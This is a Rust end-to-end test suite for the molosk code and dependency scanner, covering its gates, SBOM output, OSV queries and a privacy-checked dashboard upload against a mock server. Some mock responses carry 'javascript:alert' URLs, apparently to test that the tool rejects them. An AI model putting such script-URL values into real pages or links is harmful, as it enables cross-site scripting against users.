//! End-to-end tests: run the `molosk` binary against the projects in
//! `tests/fixtures/` and against a fake local HTTP server (OSV + dashboard).

use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::{Arc, Mutex};

use serde_json::{json, Value};

fn fixture(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests").join("fixtures").join(name)
}

fn tmp(name: &str) -> PathBuf {
    let dir = Path::new(env!("CARGO_TARGET_TMPDIR")).join(format!("{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// The binary with a clean environment: no proxy, no inherited credentials.
fn molosk(config_dir: &Path) -> Command {
    let mut c = Command::new(env!("CARGO_BIN_EXE_molosk"));
    for k in ["MOLOSK_SERVER", "MOLOSK_TOKEN", "MOLOSK_OSV_URL", "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "http_proxy", "https_proxy", "all_proxy", "FORCE_COLOR", "CLICOLOR_FORCE", "LC_ALL", "LC_MESSAGES", "LANG"] {
        c.env_remove(k);
    }
    // fixed language: the tests must not depend on the language of the machine running them
    c.env("NO_PROXY", "127.0.0.1,localhost").env("MOLOSK_CONFIG_DIR", config_dir).env("NO_COLOR", "1").env("MOLOSK_LANG", "pt-BR");
    c
}

/// Like `molosk`, but without `MOLOSK_LANG`: the language comes from the other sources.
fn molosk_no_lang(config_dir: &Path) -> Command {
    let mut c = molosk(config_dir);
    c.env_remove("MOLOSK_LANG");
    c
}

fn run(c: &mut Command) -> (i32, String, String) {
    let Output { status, stdout, stderr } = c.output().expect("could not run the binary");
    (status.code().unwrap_or(-1), String::from_utf8_lossy(&stdout).into_owned(), String::from_utf8_lossy(&stderr).into_owned())
}

/// Runs the command with `input` on the standard input (a pipe, not a terminal).
fn run_with_stdin(c: &mut Command, input: &str) -> (i32, String, String) {
    let mut child = c.stdin(std::process::Stdio::piped()).stdout(std::process::Stdio::piped()).stderr(std::process::Stdio::piped()).spawn().expect("could not run the binary");
    child.stdin.take().unwrap().write_all(input.as_bytes()).unwrap();
    let Output { status, stdout, stderr } = child.wait_with_output().unwrap();
    (status.code().unwrap_or(-1), String::from_utf8_lossy(&stdout).into_owned(), String::from_utf8_lossy(&stderr).into_owned())
}

fn token() -> String {
    format!("mlk_{}", "Ab3dEf6hIj".repeat(4))
}

// ---------- fake server ----------

/// Address of the public report the fake dashboard answers for the project called `publicado`.
const PUBLIC_REPORT: &str = "https://app.molosk.com/r/Ab3dEf6hIj9kLm2nOp5qRs";
/// Address of the badge of that report.
const PUBLIC_BADGE: &str = "https://app.molosk.com/api/public/reports/Ab3dEf6hIj9kLm2nOp5qRs/badge.svg";

#[derive(Clone, Debug)]
struct Request {
    method: String,
    path: String,
    auth: Option<String>,
    body: String,
}

struct Mock {
    url: String,
    requests: Arc<Mutex<Vec<Request>>>,
}

impl Mock {
    fn seen(&self) -> Vec<Request> {
        self.requests.lock().unwrap().clone()
    }
    fn count(&self, method: &str, prefix: &str) -> usize {
        self.seen().iter().filter(|r| r.method == method && r.path.starts_with(prefix)).count()
    }
}

fn respond(mut stream: TcpStream, status: &str, body: &Value) {
    let text = body.to_string();
    let _ = write!(stream, "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{text}", text.len());
    let _ = stream.flush();
}

fn handle(stream: TcpStream, requests: &Mutex<Vec<Request>>, valid_token: &str) {
    let mut reader = BufReader::new(stream.try_clone().unwrap());
    let mut first = String::new();
    if reader.read_line(&mut first).unwrap_or(0) == 0 {
        return;
    }
    let mut parts = first.split_whitespace();
    let (method, path) = (parts.next().unwrap_or("").to_string(), parts.next().unwrap_or("").to_string());
    let (mut len, mut auth) = (0usize, None);
    loop {
        let mut line = String::new();
        if reader.read_line(&mut line).unwrap_or(0) == 0 || line.trim().is_empty() {
            break;
        }
        if let Some((k, v)) = line.split_once(':') {
            match k.to_ascii_lowercase().as_str() {
                "content-length" => len = v.trim().parse().unwrap_or(0),
                "authorization" => auth = Some(v.trim().to_string()),
                _ => {}
            }
        }
    }
    let mut body = vec![0u8; len];
    reader.read_exact(&mut body).unwrap();
    let body = String::from_utf8_lossy(&body).into_owned();
    requests.lock().unwrap().push(Request { method: method.clone(), path: path.clone(), auth: auth.clone(), body: body.clone() });

    let authorized = auth.as_deref() == Some(&format!("Bearer {valid_token}"));
    // `/redirect-to/<port>/<rest>` answers with a redirect to another local server
    if let Some((port, rest)) = path.strip_prefix("/redirect-to/").and_then(|p| p.split_once('/')) {
        let mut stream = stream;
        let _ = write!(stream, "HTTP/1.1 307 Temporary Redirect\r\nLocation: http://127.0.0.1:{port}/{rest}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
        let _ = stream.flush();
        return;
    }
    match (method.as_str(), path.as_str()) {
        ("POST", "/v1/querybatch") => {
            let q: Value = serde_json::from_str(&body).unwrap();
            let results: Vec<Value> = q["queries"]
                .as_array()
                .unwrap()
                .iter()
                .map(|x| if x["package"]["name"] == "lodash" { json!({ "vulns": [{ "id": "GHSA-TEST-0001", "modified": "2024-01-01T00:00:00Z" }] }) } else { json!({}) })
                .collect();
            respond(stream, "200 OK", &json!({ "results": results }));
        }
        ("GET", "/v1/vulns/GHSA-TEST-0001") => respond(
            stream,
            "200 OK",
            &json!({
                "id": "GHSA-TEST-0001",
                "aliases": ["CVE-2099-0001"],
                "summary": "Falha de teste no lodash",
                "database_specific": { "severity": "HIGH" },
                "affected": [{ "package": { "ecosystem": "npm", "name": "lodash" }, "ranges": [{ "type": "SEMVER", "events": [{ "introduced": "0" }, { "fixed": "4.17.21" }] }] }]
            }),
        ),
        ("GET", "/api/v1/whoami") if authorized => respond(stream, "200 OK", &json!({ "email": "ana@example.com", "name": "Ana" })),
        ("POST", "/api/v1/ingest") if authorized => {
            let mut reply = json!({ "id": "66f0c0ffee0000000000abcd", "url": "/painel/analises/66f0c0ffee0000000000abcd" });
            // the public report is told only for the projects that already have one. `antigo-*`: a dashboard from before the site banners
            let sent: Value = serde_json::from_str(&body).unwrap_or(Value::Null);
            match sent["project"]["name"].as_str() {
                Some("publicado") => {
                    reply["publicUrl"] = json!(PUBLIC_REPORT);
                    reply["badgeUrl"] = json!(PUBLIC_BADGE);
                    reply["badges"] = json!(["grade", "ratings", "vulns", "summary"]);
                }
                Some("antigo-publicado") => reply["publicUrl"] = json!(PUBLIC_REPORT),
                Some("antigo-ruim") => reply["publicUrl"] = json!("javascript:alert(1)"),
                _ => {}
            }
            // the scans of the waiting tests are identified by the project name
            if let Some(name) = sent["project"]["name"].as_str().filter(|n| n.starts_with("wait-")) {
                reply["id"] = json!(name);
            }
            respond(stream, "201 Created", &reply)
        }
        ("POST", "/api/v1/public-report") if authorized => {
            let sent: Value = serde_json::from_str(&body).unwrap_or(Value::Null);
            match sent["project"].as_str().unwrap_or("") {
                p if p.starts_with("antigo-") => respond(stream, "404 Not Found", &json!({ "error": "Não encontrado" })),
                "desligado" => respond(stream, "200 OK", &json!({ "project": "desligado", "published": false })),
                "sem-resposta" => respond(stream, "503 Service Unavailable", &json!({ "error": "Tente de novo" })),
                "ruim" => respond(stream, "200 OK", &json!({ "published": true, "url": "javascript:alert(1)", "badgeUrl": "javascript:alert(2)", "badges": ["vulns"] })),
                p => respond(stream, "200 OK", &json!({ "project": p, "published": true, "url": PUBLIC_REPORT, "badgeUrl": PUBLIC_BADGE, "badges": ["grade", "ratings", "vulns", "summary", "novo-modelo"] })),
            }
        }
        ("GET", p) if authorized && p.starts_with("/api/v1/scans/") => {
            let asked = requests.lock().unwrap().iter().filter(|r| r.path == path).count();
            let running = json!({ "status": "running", "stalled": false, "progress": { "pct": 40, "current": 2, "total": 5 } });
            match (p.trim_start_matches("/api/v1/scans/"), asked) {
                ("wait-queue", 1) => respond(stream, "200 OK", &json!({ "status": "queued", "position": 2, "stalled": false })),
                ("wait-queue", 2) | ("wait-gone" | "wait-failed", 1) | ("wait-slow", _) => respond(stream, "200 OK", &running),
                ("wait-failed", _) => respond(stream, "200 OK", &json!({ "status": "failed" })),
                ("wait-canceled", _) => respond(stream, "200 OK", &json!({ "status": "canceled" })),
                ("wait-gone" | "wait-old", _) => respond(stream, "404 Not Found", &json!({ "error": "Análise não encontrada" })),
                ("wait-odd", _) => respond(stream, "200 OK", &json!({ "status": "something-new" })),
                ("wait-flaky", 1) => respond(stream, "503 Service Unavailable", &json!({ "error": "Tente de novo" })),
                _ => respond(
                    stream,
                    "200 OK",
                    &json!({ "status": "done", "result": { "reputation": 87, "risk": "atencao", "publicCount": 3, "privateCount": 1, "withOpenVulns": 1 } }),
                ),
            }
        }
        (_, p) if p.starts_with("/api/") => respond(stream, "401 Unauthorized", &json!({ "error": "Token inválido ou revogado." })),
        _ => respond(stream, "404 Not Found", &json!({ "error": "não encontrado" })),
    }
}

fn mock() -> Mock {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    let requests = Arc::new(Mutex::new(Vec::new()));
    let shared = requests.clone();
    let valid = token();
    std::thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let shared = shared.clone();
            let valid = valid.clone();
            std::thread::spawn(move || handle(stream, &shared, &valid));
        }
    });
    Mock { url, requests }
}

// ---------- tests ----------

#[test]
fn clean_project_gets_all_a() {
    let cfg = tmp("limpo");
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--fail-on", "minor", "--fail-on-rating", "B"]).arg(fixture("clean")));
    assert_eq!(code, 0, "{err}");
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["schema"], "molosk.report/1");
    assert_eq!(r["ratings"], json!({ "suspicion": "A", "security": "A", "reliability": "A", "maintainability": "A" }));
    assert_eq!(r["findings"].as_array().unwrap().len(), 0);
    assert_eq!(r["metrics"]["files"], 2);
    assert_eq!(r["dependencies"].as_array().unwrap().len(), 2);
    assert_eq!(r["vulnerabilities"]["checked"], false);
    assert_eq!(r["gate"]["failed"], false);
    assert_eq!(r["project"]["name"], "clean");
}

/// A small project with a coverage report, a lock file that states licenses and its own limits.
fn governed_project(name: &str) -> PathBuf {
    let dir = tmp(name);
    std::fs::create_dir_all(dir.join("src")).unwrap();
    std::fs::create_dir_all(dir.join("coverage")).unwrap();
    std::fs::write(dir.join("src/app.js"), "const a = 1;\nif (a === NaN) { console.log('x'); }\n").unwrap();
    std::fs::write(dir.join("coverage/lcov.info"), "TN:\nSF:src/app.js\nDA:1,1\nDA:2,0\nDA:3,1\nLF:3\nLH:2\nend_of_record\n").unwrap();
    std::fs::write(dir.join("package.json"), r#"{ "name": "demo", "version": "1.0.0", "dependencies": { "left-pad": "1.3.0", "gpl-thing": "2.0.0" } }"#).unwrap();
    std::fs::write(
        dir.join("package-lock.json"),
        r#"{ "name": "demo", "lockfileVersion": 3, "packages": { "": { "name": "demo" },
            "node_modules/left-pad": { "version": "1.3.0", "license": "WTFPL" },
            "node_modules/gpl-thing": { "version": "2.0.0", "license": "GPL-3.0-only" },
            "node_modules/dual": { "version": "0.1.0", "license": "(MIT OR GPL-3.0-only)" } } }"#,
    )
    .unwrap();
    dir
}

#[test]
fn coverage_licenses_and_the_limits_of_the_project() {
    let cfg = tmp("governanca-cfg");
    let dir = governed_project("governanca");
    // nothing asked: the coverage report in the usual place is read, the licenses are listed, nothing fails
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json"]).arg(&dir));
    assert_eq!(code, 0, "{err}");
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["coverage"]["lineRate"], 66.7);
    assert_eq!(r["coverage"]["sources"], json!(["coverage/lcov.info"]));
    assert_eq!(r["coverage"]["leastCovered"][0]["file"], "src/app.js");
    assert_eq!(r["licenses"]["known"], 3);
    assert_eq!(r["licenses"]["byLicense"]["WTFPL"], 1);
    assert_eq!(r["licenses"]["denied"], json!([]));
    let dual = r["dependencies"].as_array().unwrap().iter().find(|d| d["name"] == "dual").unwrap();
    assert_eq!(dual["license"], "(MIT OR GPL-3.0-only)");
    // the coverage report is not source code
    assert_eq!(r["metrics"]["languages"].as_object().unwrap().keys().filter(|k| k.contains("lcov")).count(), 0);
    let (_, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--no-coverage", "--format", "json"]).arg(&dir));
    assert!(serde_json::from_str::<Value>(&out).unwrap().get("coverage").is_none());

    // the limits of the project
    std::fs::write(
        dir.join("molosk.toml"),
        "[gate]\nmin_coverage = 80\nmax_findings = { bug = 0 }\nfail_on_vulnerability = \"high\"\n[licenses]\ndeny = [\"GPL-3.0*\"]\nallow = [\"MIT\", \"ISC\"]\n",
    )
    .unwrap();
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline"]).arg(&dir));
    assert_eq!(code, 1, "{err}");
    for needle in [
        "Cobertura de testes: 66,7% das linhas (2 de 3) · coverage/lcov.info",
        "a cobertura de linhas é 66,7% (mínimo: 80,0%)",
        "1 achado(s) do tipo bug (limite: 0)",
        "gpl-thing 2.0.0: a licença GPL-3.0-only é recusada pelo projeto",
        "left-pad 1.3.0: a licença WTFPL não está entre as aceitas pelo projeto",
        "1 dependência(s) com licença recusada pelo projeto",
    ] {
        assert!(out.contains(needle), "{needle}\n{out}");
    }
    // `dual` may be used under MIT: it is neither refused nor outside the accepted ones
    assert!(!out.contains("dual 0.1.0"), "{out}");
    let (code, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--format", "html"]).arg(&dir));
    assert_eq!(code, 1);
    assert!(out.contains("Cobertura de testes: 66,7%") && out.contains("GPL-3.0-only é recusada"), "html");

    // a report named on the command line; one that is not a coverage report is a usage error
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--coverage"]).arg(dir.join("package.json")).arg(&dir));
    assert_eq!(code, 2);
    assert!(err.contains("não é um relatório de cobertura"), "{err}");
    std::fs::write(dir.join("molosk.toml"), "[coverage]\nreports = [\"../outside.info\"]\n").unwrap();
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline"]).arg(&dir));
    assert_eq!(code, 2);
    assert!(err.contains("precisam estar dentro do projeto"), "{err}");
    for (toml, needle) in [
        ("[gate]\nmin_coverage = 140\n", "porcentagem inválida"),
        ("[gate]\nmax_findings = { warnings = 1 }\n", "tipo de achado desconhecido"),
        ("[gate]\nfail_on_vulnerability = \"awful\"\n", "gravidade de vulnerabilidade inválida"),
    ] {
        std::fs::write(dir.join("molosk.toml"), toml).unwrap();
        let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline"]).arg(&dir));
        assert_eq!(code, 2, "{toml}");
        assert!(err.contains(needle), "{toml}: {err}");
    }
}

#[test]
fn baseline_and_sbom() {
    let cfg = tmp("baseline-cfg");
    let dir = governed_project("baseline");
    let base = dir.join("base.json");
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "-o"]).arg(&base).arg(&dir));
    assert_eq!(code, 0, "{err}");

    // nothing changed: everything is already known, and a gate on new code passes
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on", "minor", "--new-code-only", "--baseline"]).arg(&base).arg(&dir));
    assert_eq!(code, 0, "{err}\n{out}");
    assert!(out.contains("0 novo(s), 1 já conhecido(s), 0 que não aparece(m) mais"), "{out}");
    // the same gate over everything fails
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on", "minor", "--baseline"]).arg(&base).arg(&dir));
    assert_eq!(code, 1);

    // a line above moves the old finding down; a new one comes in
    std::fs::write(dir.join("src/app.js"), "// moved\nconst a = 1;\nif (a === NaN) { console.log('x'); }\nif (a !== NaN) { console.log('y'); }\n").unwrap();
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--fail-on", "minor", "--new-code-only", "--baseline"]).arg(&base).arg(&dir));
    assert_eq!(code, 1, "{err}");
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["baseline"]["newFindings"], 1);
    assert_eq!(r["baseline"]["known"], 1);
    let new: Vec<(u64, bool)> = r["findings"].as_array().unwrap().iter().map(|f| (f["line"].as_u64().unwrap(), f["new"].as_bool().unwrap())).collect();
    assert_eq!(new, [(3, false), (4, true)]);
    assert!(r["gate"]["reasons"][0].as_str().unwrap().contains("1 achado(s) novo(s)"), "{}", r["gate"]);
    let (_, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--format", "sarif", "--baseline"]).arg(&base).arg(&dir));
    let sarif: Value = serde_json::from_str(&out).unwrap();
    let states: Vec<&str> = sarif["runs"][0]["results"].as_array().unwrap().iter().filter_map(|x| x["baselineState"].as_str()).collect();
    assert_eq!(states, ["unchanged", "new"]);
    // the standards of the rule go as tags
    let tags = sarif["runs"][0]["tool"]["driver"]["rules"][0]["properties"]["tags"].as_array().unwrap();
    assert!(!tags.is_empty());

    // a baseline that is not a report, or is not there
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--baseline"]).arg(dir.join("package.json")).arg(&dir));
    assert_eq!(code, 2);
    assert!(err.contains("não é um relatório gravado por"), "{err}");
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--baseline"]).arg(dir.join("missing.json")).arg(&dir));
    assert_eq!(code, 2);

    // SBOM: CycloneDX by default, SPDX by name or by option
    let cdx = dir.join("out").join("bom.json");
    std::fs::create_dir_all(dir.join("out")).unwrap();
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--sbom"]).arg(&cdx).arg(&dir));
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("SBOM gravado em") && err.contains("CycloneDX 1.5, 3 componentes"), "{err}");
    let bom: Value = serde_json::from_str(&std::fs::read_to_string(&cdx).unwrap()).unwrap();
    assert_eq!(bom["bomFormat"], "CycloneDX");
    let components = bom["components"].as_array().unwrap();
    assert_eq!(components.len(), 3);
    assert!(components.iter().any(|c| c["purl"] == "pkg:npm/left-pad@1.3.0" && c["licenses"] == json!([{ "expression": "WTFPL" }])), "{components:?}");
    let spdx = dir.join("out").join("bom.spdx.json");
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--sbom"]).arg(&spdx).arg(&dir));
    assert_eq!(code, 0, "{err}");
    assert!(std::fs::read_to_string(&spdx).unwrap().contains("\"spdxVersion\": \"SPDX-2.3\""));
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--sbom-format", "spdx", "--sbom"]).arg(&cdx).arg(&dir));
    assert_eq!(code, 0);
    assert!(std::fs::read_to_string(&cdx).unwrap().contains("SPDX-2.3"));
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--sbom-format", "xml", "--sbom"]).arg(&cdx).arg(&dir));
    assert_eq!(code, 2);
    assert!(err.contains("formato de SBOM inválido"), "{err}");
    // the SBOM is the dependencies: it cannot be asked for without them
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--no-deps", "--sbom"]).arg(&cdx).arg(&dir));
    assert_eq!(code, 2);
}

#[test]
fn suspicious_project_fails_the_gates() {
    let cfg = tmp("suspeito");
    let dir = fixture("suspicious-node");
    // no gate: exit code 0 even with findings
    let (code, out, _) = run(molosk(&cfg).args(["scan", "--offline"]).arg(&dir));
    assert_eq!(code, 0);
    for needle in ["S061", "S060", "S052", "V002", "V004", "B001", "scripts/setup.js", "privada"] {
        assert!(out.contains(needle), "missing {needle} in:\n{out}");
    }
    assert!(!out.contains('\x1b'));
    assert!(!out.contains("Tr0ub4dor"), "the sample password does not show up even in the local report");

    let (code, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on", "critical"]).arg(&dir));
    assert_eq!(code, 1);
    assert!(out.contains("REPROVADO"));
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on", "blocker"]).arg(&dir));
    assert_eq!(code, 0, "there is no blocker finding");
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on-rating", "D", "--format", "json", "--output"]).arg(cfg.join("r.json")).arg(&dir));
    assert_eq!(code, 1);
    assert!(err.contains("portão de qualidade reprovado"), "{err}");
    let r: Value = serde_json::from_str(&std::fs::read_to_string(cfg.join("r.json")).unwrap()).unwrap();
    assert_eq!(r["ratings"]["suspicion"], "D");
    assert_eq!(r["gate"]["failed"], true);
    assert_eq!(r["installFiles"], json!(["scripts/setup.js"]));

    // dependencies only / code only
    let (_, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--no-code", "--format", "json"]).arg(&dir));
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["findings"].as_array().unwrap().len(), 0);
    assert_eq!(r["dependencies"].as_array().unwrap().len(), 6);
    let (_, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--no-deps", "--format", "json"]).arg(&dir));
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["dependencies"].as_array().unwrap().len(), 0);
    assert!(!r["findings"].as_array().unwrap().is_empty());

    // --exclude keeps the install script out of the scan
    let (_, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--exclude", "scripts/**"]).arg(&dir));
    let r: Value = serde_json::from_str(&out).unwrap();
    assert!(!r["findings"].as_array().unwrap().iter().any(|f| f["file"] == "scripts/setup.js"));
}

#[test]
fn sarif_and_html_outputs() {
    let cfg = tmp("saidas");
    let dir = fixture("suspicious-node");
    let (code, out, _) = run(molosk(&cfg).args(["scan", "--offline", "--format", "sarif"]).arg(&dir));
    assert_eq!(code, 0);
    let s: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(s["version"], "2.1.0");
    let results = s["runs"][0]["results"].as_array().unwrap();
    assert!(results.iter().any(|r| r["ruleId"] == "V004" && r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "src/index.js"));

    let html = cfg.join("relatorio.html");
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "html", "-o"]).arg(&html).arg(&dir));
    assert_eq!(code, 0);
    assert!(out.is_empty() && err.contains("relatório gravado"));
    let text = std::fs::read_to_string(&html).unwrap();
    assert!(text.starts_with("<!DOCTYPE html>") && text.contains("S061") && text.contains("lodash"));
}

#[test]
fn many_ecosystems_and_private_libraries() {
    let cfg = tmp("multi");
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json"]).arg(fixture("multi")));
    assert_eq!(code, 0, "the molosk.toml gate (blocker) does not fail: {err}");
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["project"]["name"], "multi-sample", "the name comes from molosk.toml");
    let deps = r["dependencies"].as_array().unwrap();
    let get = |name: &str| deps.iter().find(|d| d["name"] == name).unwrap_or_else(|| panic!("no {name}"));
    let ecos: std::collections::BTreeSet<&str> = deps.iter().map(|d| d["eco"].as_str().unwrap()).collect();
    assert_eq!(ecos.into_iter().collect::<Vec<_>>(), ["cargo", "gem", "go", "maven", "nuget", "php", "pypi"]);
    assert_eq!(get("serde")["version"], "1.0.197");
    assert_eq!(get("serde")["locked"], true);
    assert_eq!(get("libc")["direct"], false);
    assert_eq!(get("tempfile")["scope"], "dev");
    assert_eq!(get("local")["local"], true);
    assert_eq!(get("org.apache.logging.log4j:log4j-core")["version"], "2.14.1");
    assert_eq!(get("golang.org/x/text")["direct"], false);
    for private in ["Acme.Billing", "internal-util", "internal-common"] {
        assert_eq!(get(private)["private"], true, "{private}");
    }
    assert_eq!(get("Newtonsoft.Json")["private"], false);
    assert!(r["findings"].as_array().unwrap().iter().any(|f| f["rule"] == "B010" && f["file"] == "rust/src/main.rs"));
}

#[test]
fn offline_makes_no_network_calls() {
    let cfg = tmp("offline");
    let m = mock();
    let (code, _, _) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).env("MOLOSK_SERVER", &m.url).env("MOLOSK_TOKEN", token()).args(["scan", "--offline"]).arg(fixture("suspicious-node")));
    assert_eq!(code, 0);
    assert!(m.seen().is_empty(), "with --offline there must be no requests: {:?}", m.seen());
    // --offline and --upload cannot be combined
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--upload"]).arg(fixture("clean")));
    assert_eq!(code, 2);
}

#[test]
fn vulnerabilities_upload_and_privacy() {
    let cfg = tmp("envio");
    let m = mock();
    let dir = fixture("suspicious-node");

    // 1. without --upload: queries OSV, does not talk to the dashboard
    let (code, out, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).env("MOLOSK_SERVER", &m.url).env("MOLOSK_TOKEN", token()).args(["scan", "--format", "json"]).arg(&dir));
    assert_eq!(code, 0, "{err}");
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["vulnerabilities"]["checked"], true);
    assert_eq!(r["vulnerabilities"]["total"], 1);
    let lodash = r["dependencies"].as_array().unwrap().iter().find(|d| d["name"] == "lodash").unwrap();
    assert_eq!(lodash["vulns"][0]["cve"], "CVE-2099-0001");
    assert_eq!(lodash["vulns"][0]["severity"], "HIGH");
    assert_eq!(lodash["vulns"][0]["fixed"], "4.17.21");
    assert_eq!(m.count("POST", "/api/"), 0, "without --upload nothing goes to the dashboard");
    assert_eq!(m.count("POST", "/v1/querybatch"), 1);

    // OSV receives only ecosystem, name and version; never the private or the local library
    let batch = m.seen().into_iter().find(|r| r.path == "/v1/querybatch").unwrap();
    assert!(batch.auth.is_none(), "the dashboard token is not sent to OSV");
    let q: Value = serde_json::from_str(&batch.body).unwrap();
    let names: Vec<&str> = q["queries"].as_array().unwrap().iter().map(|x| x["package"]["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["lodash", "minimist", "left-pad", "ms"]);
    assert!(!batch.body.contains("acme") && !batch.body.contains("sibling"));
    for x in q["queries"].as_array().unwrap() {
        let keys: Vec<&String> = x.as_object().unwrap().keys().collect();
        assert_eq!(keys, ["package", "version"]);
        assert_eq!(x["package"]["ecosystem"], "npm");
    }

    // 2. with --upload: molosk.scan/1 body, no snippets
    let (code, _, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--server", &m.url, "--token", &token(), "--project", "meu-projeto"]).arg(&dir));
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("resultados enviados") && err.contains("/painel/analises/66f0c0ffee0000000000abcd"), "{err}");
    let ingest = m.seen().into_iter().find(|r| r.path == "/api/v1/ingest").unwrap();
    assert_eq!(ingest.auth.as_deref(), Some(format!("Bearer {}", token()).as_str()));
    let p: Value = serde_json::from_str(&ingest.body).unwrap();
    assert_eq!(p["schema"], "molosk.scan/1");
    assert_eq!(p["project"]["name"], "meu-projeto");
    assert!(p["findings"].is_null());
    assert_eq!(p["ratings"]["suspicion"], "D");
    assert_eq!(p["dependencies"].as_array().unwrap().len(), 5, "the local dependency is not uploaded");
    assert!(p["rules"].as_array().unwrap().iter().any(|r| r["id"] == "S061" && r["count"] == 1 && r["files"] == 1));
    for leaked in ["snippet", "Tr0ub4dor", "execSync", "os.hostname", "require(", "CVE-2099"] {
        assert!(!ingest.body.contains(leaked), "{leaked} leaked into the upload");
    }
    let root = dir.to_string_lossy().replace('\\', "/");
    assert!(!ingest.body.replace("\\\\", "/").contains(&root), "the local path is not uploaded");

    // 3. --with-locations: rule, file and line
    let (code, _, _) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--with-locations", "--server", &m.url, "--token", &token()]).arg(&dir));
    assert_eq!(code, 0);
    let last = m.seen().into_iter().rfind(|r| r.path == "/api/v1/ingest").unwrap();
    let p: Value = serde_json::from_str(&last.body).unwrap();
    let findings = p["findings"].as_array().unwrap();
    assert!(findings.iter().any(|f| f == &json!({ "rule": "V004", "file": "src/index.js", "line": 10 })));
    assert!(!last.body.contains("snippet") && !last.body.contains("execSync"));

    // 3b. --with-code: the lines around each finding as well, with the secrets hidden, and a notice about it
    let (code, out, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--with-code", "--server", &m.url, "--token", &token()]).arg(&dir));
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("--with-code") && err.contains("escondidos") && !out.contains("Nenhum código saiu"), "{err}");
    let last = m.seen().into_iter().rfind(|r| r.path == "/api/v1/ingest").unwrap();
    let p: Value = serde_json::from_str(&last.body).unwrap();
    let findings = p["findings"].as_array().unwrap();
    let at = |rule: &str| findings.iter().find(|f| f["rule"] == rule).unwrap_or_else(|| panic!("{rule} not sent"));
    let line = |f: &Value| f["code"]["lines"][(f["line"].as_u64().unwrap() - f["code"]["start"].as_u64().unwrap()) as usize].as_str().unwrap().to_string();
    assert!(line(at("V004")).contains("execSync(`git rev-parse ${branch}`)"));
    assert_eq!(line(at("V002")), r#"const password = "••••••";"#);
    assert!(line(at("S060")).contains(r#""postinstall""#), "the hook points to its line of package.json");
    assert!(at("S061").get("code").is_none(), "a finding about the whole file has no excerpt");
    assert!(!last.body.contains("Tr0ub4dor") && !last.body.replace("\\", "/").contains(&root));
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--with-code"]).arg(&dir));
    assert_eq!(code, 2, "--with-code only makes sense with --upload: {err}");

    // 4. wrong token: the report is still produced, the exit code is 4
    let (code, out, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--server", &m.url, "--token", "mlk_errado"]).arg(&dir));
    assert_eq!(code, 4);
    assert!(out.contains("VEREDITO") && err.contains("401") && err.contains("token do scanner ausente, inválido"), "{err}");

    // 5. no server configured: usage error, before scanning
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--upload"]).arg(&dir));
    assert_eq!(code, 2);
    assert!(err.contains("--upload precisa"), "{err}");
}

/// The scan is only complete when the platform finishes the analysis: that is the default.
#[test]
